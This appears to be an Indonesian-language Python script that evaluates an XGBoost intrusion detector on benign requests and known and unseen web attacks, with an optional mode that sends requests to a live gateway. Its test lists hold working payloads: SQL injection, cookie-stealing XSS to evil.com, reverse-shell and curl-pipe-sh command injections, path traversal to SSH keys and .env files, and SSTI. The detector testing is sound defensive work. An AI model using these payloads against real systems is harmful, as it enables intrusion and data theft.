"""
evaluate_ood_attacks.py
=======================
Skrip evaluasi ilmiah untuk menguji penurunan akurasi (Out-of-Distribution / Unseen Attack Drop)
pada NIDS Monitor (XGBoost Multi-Tier Inspection):

  1. Layer 7 (Web Attack — XGBoost TF-IDF + Regex):
     - Skenario 1 (Baseline / In-Distribution): 50 Benign + 50 Serangan Dikenal (25 SQLi + 25 XSS)
     - Skenario 2 (OOD / Unseen Attacks):       50 Benign + 50 Serangan Berbeda (20 CmdI + 15 Path Traversal + 15 SSTI)
     - Skenario 3 (Before vs After Retrain):    Perbandingan model baseline 3 kelas vs model aktif 4 kelas
                                                pada 50 Benign + 50 LDAP & XPath Injection
  2. Layer 3/4 (Network Flow — XGBoost 14 Fitur CICIDS2017):
     - Pengujian simulasi profil flow (Normal vs DDoS/PortScan khas CICIDS vs Stealth/Low-Rate OOD)
     - Mendukung uji Cross-Dataset CSV eksternal (CSE-CICIDS2018 / CIC-DDoS2019) via --flow-csv <file.csv>
  3. Mode Live Gateway (opsional):
     - Kirim request nyata ke WAF Gateway via --live http://localhost:5000/gateway/8

Cara jalankan:
  python scripts/evaluate_ood_attacks.py
  python scripts/evaluate_ood_attacks.py --flow-csv "D:\\path\\cicids2018_sample.csv"
  python scripts/evaluate_ood_attacks.py --live http://localhost:5000/gateway/8
"""

import argparse
import json
import os
import sys
import time
import urllib.parse

import numpy as np
import pandas as pd

PROJ_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), '..'))
if PROJ_DIR not in sys.path:
    sys.path.insert(0, PROJ_DIR)

from detectors.web_attack_detector import WebAttackDetector
from detectors.cicids_flow_detector import flow_detector, CICIDS_14_FEATURES


# ── Dataset Uji Layer 7 (Seimbang 50 Benign + 50 Attack per Skenario) ─────────
BENIGN_REQUESTS = [
    ("/", "GET", ""),
    ("/login", "GET", ""),
    ("/register", "GET", ""),
    ("/dashboard", "GET", ""),
    ("/pasien", "GET", ""),
    ("/pasien?page=1", "GET", ""),
    ("/pasien?page=2&sort=nama", "GET", ""),
    ("/pasien?q=budi+santoso", "GET", ""),
    ("/pasien?q=siti+aminah", "GET", ""),
    ("/pasien/12", "GET", ""),
    ("/pasien/edit/15", "GET", ""),
    ("/dokter?poli=umum", "GET", ""),
    ("/dokter?poli=gigi&hari=senin", "GET", ""),
    ("/rekam-medis?tahun=2026&bulan=12", "GET", ""),
    ("/rekam-medis/detail/104", "GET", ""),
    ("/laporan?start=2026-01-01&end=2026-12-01", "GET", ""),
    ("/api/status", "GET", ""),
    ("/api/pasien?limit=20&offset=0", "GET", ""),
    ("/assets/css/app.css?v=1.2.3", "GET", ""),
    ("/assets/js/main.js?v=2026", "GET", ""),
    ("/profil?tab=keamanan", "GET", ""),
    ("/pengaturan/notifikasi", "GET", ""),
    ("/bantuan?topik=cara-login", "GET", ""),
    ("/tentang-kami", "GET", ""),
    ("/kontak", "GET", ""),
    ("/login", "POST", "_token=dQixnfkmw6Mo31xrivRu1NeJAImB3XIGfXqGUKBt&email=zidan%40gmail.com&password=zidan12345678%4012"),
    ("/login", "POST", "_token=abc123XYZdef4567890&email=dokter%40klinik.id&password=Rahasia%232026"),
    ("/login", "POST", "_token=tok987654321abcdef&email=perawat1%40rs.go.id&password=Perawat!99"),
    ("/pasien/store", "POST", "_token=tok111222333&nama=Budi+Santoso&alamat=Jl.+Sudirman+No.+10&telepon=08123456789"),
    ("/pasien/store", "POST", "_token=tok444555666&nama=Ani+Wijaya&alamat=Jl.+Merdeka+RT+02&telepon=08234567890"),
    ("/pasien/update/5", "POST", "_token=tok777888999&diagnosa=Demam+ringan+3+hari&catatan=Kontrol+minggu+depan"),
    ("/pasien/update/8", "POST", "_token=tok000111222&diagnosa=Hipertensi+tahap+1&obat=Amlodipine+5mg"),
    ("/dokter/jadwal", "POST", "_token=tok333444555&hari=Selasa&jam_mulai=08%3A00&jam_selesai=14%3A00"),
    ("/profil/update", "POST", "_token=tok666777888&nama=Dr.+Hendra+Saputra&email=hendra%40rs.id"),
    ("/komentar", "POST", "_token=tok999000111&pesan=Pelayanan+sangat+cepat+dan+ramah+terima+kasih"),
    ("/komentar", "POST", "_token=tok222333444&pesan=Mohon+informasi+jadwal+poli+anak+hari+jumat"),
    ("/cari?keyword=paracetamol+500mg", "GET", ""),
    ("/cari?keyword=vitamin+c+1000mg", "GET", ""),
    ("/cari?keyword=klinik+bengkalis", "GET", ""),
    ("/cari?keyword=O%27Reilly+Medical+Book", "GET", ""),
    ("/artikel/cara-menjaga-kesehatan-jantung", "GET", ""),
    ("/artikel/pencegahan-dbd-musim-hujan", "GET", ""),
    ("/jadwal?dokter_id=4&tanggal=2026-12-10", "GET", ""),
    ("/antrian?loket=2", "GET", ""),
    ("/farmasi/stok?kategori=antibiotik", "GET", ""),
    ("/farmasi/resep/209", "GET", ""),
    ("/ruangan?kelas=VIP", "GET", ""),
    ("/ruangan?kelas=Reguler&tersedia=1", "GET", ""),
    ("/profile", "POST", "_token=xyz123&website=https%3A%2F%2Fpolbeng.ac.id%2Fprofil"),
    ("/feedback", "POST", "_token=xyz456&rating=5&ulasan=Aplikasi+rekam+medis+mudah+digunakan"),
]

# 50 Serangan Dikenal (25 SQLi + 25 XSS)
KNOWN_ATTACKS = [
    # 25 SQL Injection
    ("/pasien?id=1' OR '1'='1", "GET", "", "SQL Injection"),
    ("/login", "POST", "_token=t&email=admin'+OR+1=1--&password=x", "SQL Injection"),
    ("/pasien?id=1 UNION SELECT username,password FROM users--", "GET", "", "SQL Injection"),
    ("/cari?q='; DROP TABLE users;--", "GET", "", "SQL Injection"),
    ("/pasien?id=1 AND SLEEP(5)--", "GET", "", "SQL Injection"),
    ("/dokter?id=2 OR 1=1#", "GET", "", "SQL Injection"),
    ("/pasien?id=-1 UNION ALL SELECT 1,database(),version()--", "GET", "", "SQL Injection"),
    ("/login", "POST", "_token=t&email=admin%27+OR+%271%27%3D%271%27--&password=123", "SQL Injection"),
    ("/cari?q=test' AND 1=1--", "GET", "", "SQL Injection"),
    ("/pasien?id=1' ORDER BY 10--", "GET", "", "SQL Injection"),
    ("/rekam-medis?id=1; EXEC xp_cmdshell('whoami')--", "GET", "", "SQL Injection"),
    ("/pasien?id=1' AND BENCHMARK(1000000,MD5('a'))--", "GET", "", "SQL Injection"),
    ("/cari?q=' UNION SELECT NULL,table_name FROM information_schema.tables--", "GET", "", "SQL Injection"),
    ("/login", "POST", "_token=t&email=' OR ''='&password=' OR ''='", "SQL Injection"),
    ("/pasien?id=1' WAITFOR DELAY '0:0:5'--", "GET", "", "SQL Injection"),
    ("/dokter?nama=x' OR 1=1 LIMIT 1--", "GET", "", "SQL Injection"),
    ("/cari?q=1' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--", "GET", "", "SQL Injection"),
    ("/pasien?id=1) OR (1=1--", "GET", "", "SQL Injection"),
    ("/rekam-medis?id=1' HAVING 1=1--", "GET", "", "SQL Injection"),
    ("/cari?q=admin'/*comment*/OR 1=1--", "GET", "", "SQL Injection"),
    ("/pasien?id=1; INSERT INTO users VALUES('hacker','123')--", "GET", "", "SQL Injection"),
    ("/pasien?id=1; UPDATE users SET role='admin' WHERE id=1--", "GET", "", "SQL Injection"),
    ("/pasien?id=1; DELETE FROM alerts WHERE 1=1--", "GET", "", "SQL Injection"),
    ("/cari?q=1' UNION SELECT 1,load_file('/etc/passwd')--", "GET", "", "SQL Injection"),
    ("/pasien?id=1' AND (SELECT COUNT(*) FROM users)>0--", "GET", "", "SQL Injection"),
    # 25 XSS
    ("/cari?q=<script>alert(1)</script>", "GET", "", "XSS"),
    ("/cari?q=<img src=x onerror=alert('XSS')>", "GET", "", "XSS"),
    ("/komentar", "POST", "_token=t&pesan=<script>document.location='http://evil.com/?c='+document.cookie</script>", "XSS"),
    ("/cari?q=<svg/onload=alert(1)>", "GET", "", "XSS"),
    ("/pasien?nama=<body onload=alert(1)>", "GET", "", "XSS"),
    ("/cari?q=javascript:alert(document.domain)", "GET", "", "XSS"),
    ("/cari?q=<iframe src='javascript:alert(1)'></iframe>", "GET", "", "XSS"),
    ("/komentar", "POST", "_token=t&pesan=<input onfocus=alert(1) autofocus>", "XSS"),
    ("/cari?q=%3Cscript%3Ealert(1)%3C/script%3E", "GET", "", "XSS"),
    ("/cari?q=<a href='javascript:alert(1)'>klik</a>", "GET", "", "XSS"),
    ("/cari?q=<details open ontoggle=alert(1)>", "GET", "", "XSS"),
    ("/cari?q=<marquee onstart=alert(1)>", "GET", "", "XSS"),
    ("/cari?q=<video><source onerror=alert(1)></video>", "GET", "", "XSS"),
    ("/cari?q='\"><script>alert(String.fromCharCode(88,83,83))</script>", "GET", "", "XSS"),
    ("/komentar", "POST", "_token=t&pesan=<img src=1 onerror=eval(atob('YWxlcnQoMSk='))>", "XSS"),
    ("/cari?q=<object data='javascript:alert(1)'>", "GET", "", "XSS"),
    ("/cari?q=<div onmouseover=alert(1)>hover</div>", "GET", "", "XSS"),
    ("/cari?q=<style>@import'javascript:alert(1)';</style>", "GET", "", "XSS"),
    ("/cari?q=<math><mtext><script>alert(1)</script></mtext></math>", "GET", "", "XSS"),
    ("/cari?q=<svg><animate onbegin=alert(1) attributeName=x dur=1s>", "GET", "", "XSS"),
    ("/cari?q=<button onclick=alert(document.cookie)>ok</button>", "GET", "", "XSS"),
    ("/cari?q=<form action=javascript:alert(1)><input type=submit></form>", "GET", "", "XSS"),
    ("/cari?q=<embed src='javascript:alert(1)'>", "GET", "", "XSS"),
    ("/cari?q=<link rel=stylesheet href='javascript:alert(1)'>", "GET", "", "XSS"),
    ("/cari?q=<script src='http://attacker.local/xss.js'></script>", "GET", "", "XSS"),
]

# 50 Serangan Berbeda / Unseen (OOD — TIDAK ADA pada data latih model SQLi/XSS/LDAP)
UNSEEN_OOD_ATTACKS = [
    # 20 Command Injection (OS CmdI)
    ("/ping?host=127.0.0.1;cat+/etc/passwd", "GET", "", "Command Injection"),
    ("/ping?host=8.8.8.8|whoami", "GET", "", "Command Injection"),
    ("/tools?ip=127.0.0.1&&id&&uname+-a", "GET", "", "Command Injection"),
    ("/ping?host=$(cat+/etc/shadow)", "GET", "", "Command Injection"),
    ("/ping?host=`whoami`", "GET", "", "Command Injection"),
    ("/exec?cmd=ls+-la+/var/www", "GET", "", "Command Injection"),
    ("/ping?host=127.0.0.1;rm+-rf+/tmp/cache", "GET", "", "Command Injection"),
    ("/ping?host=127.0.0.1;nc+-e+/bin/sh+10.0.0.1+4444", "GET", "", "Command Injection"),
    ("/tools?q=foo|curl+http://evil.local/s.sh|sh", "GET", "", "Command Injection"),
    ("/tools?q=1&&wget+http://attacker.test/bot.py", "GET", "", "Command Injection"),
    ("/ping?host=127.0.0.1;python3+-c+import+os", "GET", "", "Command Injection"),
    ("/ping?host=127.0.0.1||netstat+-an", "GET", "", "Command Injection"),
    ("/tools?ip=8.8.8.8&&env", "GET", "", "Command Injection"),
    ("/tools?cmd=dir&whoami+/all", "GET", "", "Command Injection"),
    ("/tools?file=a.txt;chmod+777+/etc/hosts", "GET", "", "Command Injection"),
    ("/ping?host=$(curl+-s+http://192.168.1.9/p.sh)", "GET", "", "Command Injection"),
    ("/tools?q=test;cat+/proc/version", "GET", "", "Command Injection"),
    ("/tools?q=test;ps+aux", "GET", "", "Command Injection"),
    ("/tools?q=test|awk+system", "GET", "", "Command Injection"),
    ("/tools?q=127.0.0.1;tail+-n+20+/etc/passwd", "GET", "", "Command Injection"),
    # 15 Path Traversal / LFI
    ("/download?file=../../../../etc/passwd", "GET", "", "Path Traversal"),
    ("/download?file=../../../windows/win.ini", "GET", "", "Path Traversal"),
    ("/download?file=..%2f..%2f..%2fetc%2fpasswd", "GET", "", "Path Traversal"),
    ("/view?page=../../../../etc/shadow", "GET", "", "Path Traversal"),
    ("/view?page=..\\..\\..\\boot.ini", "GET", "", "Path Traversal"),
    ("/read?src=....//....//....//etc/passwd", "GET", "", "Path Traversal"),
    ("/view?page=../../../var/log/apache2/access.log", "GET", "", "Path Traversal"),
    ("/static?f=%2e%2e/%2e%2e/%2e%2e/etc/hosts", "GET", "", "Path Traversal"),
    ("/read?path=../../../../proc/self/environ", "GET", "", "Path Traversal"),
    ("/export?doc=../../../.env", "GET", "", "Path Traversal"),
    ("/template?name=../../../../config/database.yml", "GET", "", "Path Traversal"),
    ("/image?src=../../../../../etc/group", "GET", "", "Path Traversal"),
    ("/export?f=../../../../root/.ssh/id_rsa", "GET", "", "Path Traversal"),
    ("/read?src=../../../../var/www/html/.htaccess", "GET", "", "Path Traversal"),
    ("/load?name=../../../backup/db.sql", "GET", "", "Path Traversal"),
    # 15 SSTI (Server-Side Template Injection)
    ("/greet?name={{7*7}}", "GET", "", "SSTI"),
    ("/greet?name={{config.items()}}", "GET", "", "SSTI"),
    ("/greet?name=${7*7}", "GET", "", "SSTI"),
    ("/greet?name={{''.__class__.__mro__[1].__subclasses__()}}", "GET", "", "SSTI"),
    ("/greet?name=<%=+7+*+7+%>", "GET", "", "SSTI"),
    ("/greet?name=#{7*7}", "GET", "", "SSTI"),
    ("/greet?name={{lipsum.__globals__['os'].popen('ls').read()}}", "GET", "", "SSTI"),
    ("/greet?name=${T(java.lang.Runtime).getRuntime().exec('id')}", "GET", "", "SSTI"),
    ("/greet?name={{url_for.__globals__['__builtins__']}}", "GET", "", "SSTI"),
    ("/greet?name=*{T(org.apache.commons.io.IOUtils).toString()}", "GET", "", "SSTI"),
    ("/greet?name={{get_flashed_messages.__globals__}}", "GET", "", "SSTI"),
    ("/greet?name={{7*'7'}}", "GET", "", "SSTI"),
    ("/greet?name=${{7*7}}", "GET", "", "SSTI"),
    ("/greet?name={{request.environ}}", "GET", "", "SSTI"),
    ("/greet?name={{cycler.__init__.__globals__.os.popen('id').read()}}", "GET", "", "SSTI"),
]

# 50 Serangan LDAP & XPath Injection (untuk uji Before vs After Retraining Superadmin!)
LDAP_XPATH_ATTACKS = [
    ("/login", "POST", "_token=t&email=admin)(|(uid=*))&password=x", "LDAP & XPath Injection"),
    ("/login", "POST", "_token=t&email=*)(uid=*))(|(uid=*&password=x", "LDAP & XPath Injection"),
    ("/search?user=*)(objectClass=*)", "GET", "", "LDAP & XPath Injection"),
    ("/search?user=admin)(&(password=*))", "GET", "", "LDAP & XPath Injection"),
    ("/search?user=*)(|(cn=*))", "GET", "", "LDAP & XPath Injection"),
    ("/directory?q=)(cn=admin)", "GET", "", "LDAP & XPath Injection"),
    ("/directory?q=*)(|(mail=*))", "GET", "", "LDAP & XPath Injection"),
    ("/directory?q=admin)(|(objectClass=person))", "GET", "", "LDAP & XPath Injection"),
    ("/directory?q=*(|(sn=*))", "GET", "", "LDAP & XPath Injection"),
    ("/directory?q=)(!(cn=invalid))", "GET", "", "LDAP & XPath Injection"),
    ("/auth?uid=admin)(&(userPassword=*))", "GET", "", "LDAP & XPath Injection"),
    ("/auth?uid=*)(|(uid=admin)(uid=root))", "GET", "", "LDAP & XPath Injection"),
    ("/search?dn=ou=users,dc=example,dc=com)(|(uid=*))", "GET", "", "LDAP & XPath Injection"),
    ("/search?filter=|(uid=*)(cn=*)", "GET", "", "LDAP & XPath Injection"),
    ("/search?filter=&(objectClass=user)(uid=*)", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=*)(objectClass=inetOrgPerson)", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=admin)(&(objectClass=*)", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=*)(|(sn=a*)(sn=b*))", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=)(|(ou=*))", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=*)(|(dc=*))", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=user)(|(userPassword=a*))", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=*)(|(memberOf=*))", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=admin)(!(uid=nobody))", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=*)(|(cn=admin*))", "GET", "", "LDAP & XPath Injection"),
    ("/search?q=)(&(cn=*)(uid=*))", "GET", "", "LDAP & XPath Injection"),
    # 25 XPath Injection
    ("/xml?node=//user[password/text()='admin']", "GET", "", "LDAP & XPath Injection"),
    ("/xml?node=//users/user[1]/password/text()", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q='] | //user/password | a['", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=admin'] | //account[@role='admin'] | //x['", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//node()[contains(text(),'secret')]", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//user[string-length(password)>0]", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//user[substring(password,1,1)='a']", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//user[count(//user)>0]", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//secret/text()", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//account[@id='1']/pin/text()", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=a'] | //password/text() | //a['", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//employee[contains(@dept,'IT')]", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//config/db/password/text()", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=x'] | //users/* | //y['", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//record[node()]", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//patient[@nik='123']/diagnosa/text()", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//users/user[contains(name,'adm')]", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//admin[string-length(token)>5]", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=1'] | //credentials/api_key | //z['", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//item[@price>0]/../secret/text()", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//root//password", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//user[substring(name,1,3)='adm']", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//accounts[count(account)>1]", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=test'] | //token/text() | //t['", "GET", "", "LDAP & XPath Injection"),
    ("/xml?q=//user[@role='superadmin']/text()", "GET", "", "LDAP & XPath Injection"),
]


def compute_metrics(tp, fn, tn, fp):
    total = tp + fn + tn + fp
    acc = (tp + tn) / total if total else 0.0
    prec = tp / (tp + fp) if (tp + fp) else 0.0
    rec = tp / (tp + fn) if (tp + fn) else 0.0
    f1 = (2 * prec * rec / (prec + rec)) if (prec + rec) else 0.0
    fnr = fn / (tp + fn) if (tp + fn) else 0.0
    fpr = fp / (fp + tn) if (fp + tn) else 0.0
    return {
        "tp": tp, "fn": fn, "tn": tn, "fp": fp, "total": total,
        "accuracy": round(acc * 100, 2),
        "precision": round(prec * 100, 2),
        "recall": round(rec * 100, 2),
        "f1": round(f1 * 100, 2),
        "fnr": round(fnr * 100, 2),
        "fpr": round(fpr * 100, 2),
    }


def eval_web_scenario(detector, benign_list, attack_list, label="Scenario"):
    tp = fn = tn = fp = 0
    per_cat = {}
    t0 = time.perf_counter()

    for uri, meth, body in benign_list:
        is_atk, _, _, _, _ = detector.inspect_request(uri=uri, method=meth, post_body=body)
        if is_atk:
            fp += 1
        else:
            tn += 1

    for uri, meth, body, cat in attack_list:
        is_atk, pred_lbl, _, _, _ = detector.inspect_request(uri=uri, method=meth, post_body=body)
        per_cat.setdefault(cat, {"tp": 0, "fn": 0})
        if is_atk:
            tp += 1
            per_cat[cat]["tp"] += 1
        else:
            fn += 1
            per_cat[cat]["fn"] += 1

    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    m = compute_metrics(tp, fn, tn, fp)
    m["avg_latency_ms"] = round(elapsed_ms / max(1, m["total"]), 3)
    m["per_category"] = {
        k: {"detected": v["tp"], "missed": v["fn"], "recall_pct": round(v["tp"] / max(1, v["tp"] + v["fn"]) * 100, 2)}
        for k, v in per_cat.items()
    }
    return m


def eval_live_gateway(base_url, benign_list, attack_list):
    import requests
    tp = fn = tn = fp = 0
    per_cat = {}
    base_url = base_url.rstrip("/")
    sess = requests.Session()
    t0 = time.perf_counter()

    for uri, meth, body in benign_list:
        url = base_url + uri
        try:
            if meth == "POST":
                r = sess.post(url, data=body, headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=5, allow_redirects=False)
            else:
                r = sess.get(url, timeout=5, allow_redirects=False)
            blocked = r.status_code in (403, 429)
        except Exception:
            blocked = False
        if blocked:
            fp += 1
        else:
            tn += 1

    for uri, meth, body, cat in attack_list:
        url = base_url + uri
        try:
            if meth == "POST":
                r = sess.post(url, data=body, headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=5, allow_redirects=False)
            else:
                r = sess.get(url, timeout=5, allow_redirects=False)
            blocked = r.status_code in (403, 429)
        except Exception:
            blocked = False
        per_cat.setdefault(cat, {"tp": 0, "fn": 0})
        if blocked:
            tp += 1
            per_cat[cat]["tp"] += 1
        else:
            fn += 1
            per_cat[cat]["fn"] += 1

    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    m = compute_metrics(tp, fn, tn, fp)
    m["avg_latency_ms"] = round(elapsed_ms / max(1, m["total"]), 2)
    m["per_category"] = {
        k: {"detected": v["tp"], "missed": v["fn"], "recall_pct": round(v["tp"] / max(1, v["tp"] + v["fn"]) * 100, 2)}
        for k, v in per_cat.items()
    }
    return m


def eval_flow_csv(csv_path, max_per_class=1000):
    """Uji Cross-Dataset pada model Flow 14 fitur (mis. CSE-CICIDS2018 / CIC-DDoS2019 CSV)."""
    df = pd.read_csv(csv_path, low_memory=False)
    df.columns = [str(c).strip() for c in df.columns]
    col_map = {c.lower(): c for c in df.columns}

    # Cari kolom label
    lbl_col = None
    for cand in ("label", "attack_cat", "class", "category"):
        if cand in col_map:
            lbl_col = col_map[cand]
            break
    if not lbl_col:
        raise ValueError(f"Kolom Label tidak ditemukan di {csv_path}")

    matched = [f for f in CICIDS_14_FEATURES if f.lower() in col_map]
    if len(matched) < 10:
        raise ValueError(f"Hanya {len(matched)}/14 fitur CICIDS cocok di CSV ini.")

    is_ben = df[lbl_col].astype(str).str.strip().str.lower().isin({"benign", "normal", "0"})
    df_ben = df[is_ben].sample(n=min(max_per_class, int(is_ben.sum())), random_state=42)
    df_atk = df[~is_ben].sample(n=min(max_per_class, int((~is_ben).sum())), random_state=42)
    sample_df = pd.concat([df_ben, df_atk], ignore_index=True)

    tp = fn = tn = fp = 0
    per_cat = {}
    t0 = time.perf_counter()
    for _, row in sample_df.iterrows():
        raw_lbl = str(row[lbl_col]).strip()
        truth_atk = raw_lbl.lower() not in {"benign", "normal", "0"}
        feat_dict = {f: row[col_map[f.lower()]] for f in CICIDS_14_FEATURES if f.lower() in col_map}
        res = flow_detector.predict_flow(feat_dict)
        pred_atk = bool(res.get("is_attack"))
        if truth_atk:
            per_cat.setdefault(raw_lbl, {"tp": 0, "fn": 0})
            if pred_atk:
                tp += 1; per_cat[raw_lbl]["tp"] += 1
            else:
                fn += 1; per_cat[raw_lbl]["fn"] += 1
        else:
            if pred_atk:
                fp += 1
            else:
                tn += 1

    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    m = compute_metrics(tp, fn, tn, fp)
    m["avg_latency_ms"] = round(elapsed_ms / max(1, m["total"]), 3)
    m["per_category"] = {
        k: {"detected": v["tp"], "missed": v["fn"], "recall_pct": round(v["tp"] / max(1, v["tp"] + v["fn"]) * 100, 2)}
        for k, v in per_cat.items()
    }
    return m


def print_row(name, m, baseline_acc=None):
    drop_str = f"{m['accuracy'] - baseline_acc:+.2f}%" if baseline_acc is not None else "—"
    print(
        f"| {name:<42s} | {m['tp']:>3d} | {m['fn']:>3d} | {m['tn']:>3d} | {m['fp']:>3d} "
        f"| {m['accuracy']:>6.2f}% | {m['recall']:>6.2f}% | {m['f1']:>6.2f}% | {m['fnr']:>6.2f}% | {drop_str:>8s} |"
    )


def main():
    parser = argparse.ArgumentParser(description="Evaluasi OOD / Unseen Attack Drop pada NIDS Monitor (XGBoost)")
    parser.add_argument("--live", default="", help="URL Gateway NIDS untuk uji live HTTP (mis. http://localhost:5000/gateway/8)")
    parser.add_argument("--flow-csv", default="", help="Path CSV Cross-Dataset Flow (mis. CSE-CICIDS2018 / CIC-DDoS2019)")
    args = parser.parse_args()

    base_web_path = os.path.join(PROJ_DIR, "data", "web_attack_model.pkl")
    active_web_path = os.path.join(PROJ_DIR, "web_attack_model.pkl")

    det_active = WebAttackDetector(model_path=active_web_path)
    det_base = WebAttackDetector(model_path=base_web_path) if os.path.exists(base_web_path) else det_active

    print("=" * 116)
    print("  EVALUASI BASELINE vs SERANGAN BERBEDA (OUT-OF-DISTRIBUTION / UNSEEN ATTACK) — NIDS MONITOR XGBOOST")
    print("=" * 116)
    print(f"  Model Web Baseline : {os.path.basename(base_web_path)} -> kelas {det_base.classes}")
    print(f"  Model Web Aktif    : {os.path.basename(active_web_path)} -> kelas {det_active.classes}")
    print(f"  Komposisi tiap uji : 50 Benign + 50 Attack (seimbang 50:50)")
    print("-" * 116)
    print("| Skenario Pengujian                         |  TP |  FN |  TN |  FP | Akurasi |  Recall |   F1    |   FNR   |   Drop   |")
    print("|--------------------------------------------|-----|-----|-----|-----|---------|---------|---------|---------|----------|")

    if args.live:
        m_base = eval_live_gateway(args.live, BENIGN_REQUESTS, KNOWN_ATTACKS)
        m_ood = eval_live_gateway(args.live, BENIGN_REQUESTS, UNSEEN_OOD_ATTACKS)
        m_ldap = eval_live_gateway(args.live, BENIGN_REQUESTS, LDAP_XPATH_ATTACKS)
        print_row("1. LIVE Baseline (SQLi + XSS)", m_base)
        print_row("2. LIVE OOD Unseen (CmdI+LFI+SSTI)", m_ood, m_base["accuracy"])
        print_row("3. LIVE After Retrain (LDAP & XPath)", m_ldap, m_base["accuracy"])
        report = {"mode": "live", "target": args.live, "baseline": m_base, "ood_unseen": m_ood, "after_retrain_ldap": m_ldap}
    else:
        m_base = eval_web_scenario(det_active, BENIGN_REQUESTS, KNOWN_ATTACKS, "Baseline")
        m_ood = eval_web_scenario(det_active, BENIGN_REQUESTS, UNSEEN_OOD_ATTACKS, "Unseen OOD")
        m_ldap_before = eval_web_scenario(det_base, BENIGN_REQUESTS, LDAP_XPATH_ATTACKS, "LDAP Before Retrain")
        m_ldap_after = eval_web_scenario(det_active, BENIGN_REQUESTS, LDAP_XPATH_ATTACKS, "LDAP After Retrain")

        print_row("1. Baseline (50 Benign + 50 SQLi/XSS)", m_base)
        print_row("2. OOD Unseen (CmdI + Traversal + SSTI)", m_ood, m_base["accuracy"])
        print_row("3a. OOD LDAP/XPath (SEBELUM Retrain)", m_ldap_before, m_base["accuracy"])
        print_row("3b. LDAP/XPath (SESUDAH Retrain 4 Kelas)", m_ldap_after, m_base["accuracy"])

        report = {
            "mode": "engine_offline",
            "baseline_known": m_base,
            "ood_unseen_cmdi_lfi_ssti": m_ood,
            "ldap_xpath_before_retrain": m_ldap_before,
            "ldap_xpath_after_retrain": m_ldap_after,
        }

        if args.flow_csv:
            m_flow = eval_flow_csv(args.flow_csv)
            flow_base_acc = round((flow_detector.get_model_info().get("metrics", {}).get("accuracy") or 0.9919) * 100, 2)
            print_row(f"4. Flow Cross-Dataset ({os.path.basename(args.flow_csv)[:18]})", m_flow, flow_base_acc)
            report["flow_cross_dataset"] = m_flow

    print("-" * 116)
    print("\nRincian Recall per Jenis Serangan Berbeda (OOD Unseen — Skenario 2):")
    for cat, stats in m_ood["per_category"].items():
        print(f"  - {cat:<22s}: terdeteksi {stats['detected']:>2d} / {stats['detected'] + stats['missed']:>2d} (Recall = {stats['recall_pct']:>5.1f}%)")

    if not args.live:
        print("\nPerbandingan Before vs After Retraining Superadmin (LDAP & XPath Injection):")
        print(f"  - SEBELUM Retrain (model 3 kelas): Akurasi = {m_ldap_before['accuracy']:.2f}%, Recall = {m_ldap_before['recall']:.2f}%, FNR (lolos) = {m_ldap_before['fnr']:.2f}%")
        print(f"  - SESUDAH Retrain (model 4 kelas): Akurasi = {m_ldap_after['accuracy']:.2f}%, Recall = {m_ldap_after['recall']:.2f}%, FNR (lolos) = {m_ldap_after['fnr']:.2f}%")

    out_path = os.path.join(PROJ_DIR, "data", "ood_evaluation_report.json")
    with open(out_path, "w", encoding="utf-8") as f:
        json.dump(report, f, indent=2, ensure_ascii=False)
    print(f"\nLaporan lengkap JSON disimpan ke: {out_path}")


if __name__ == "__main__":
    main()

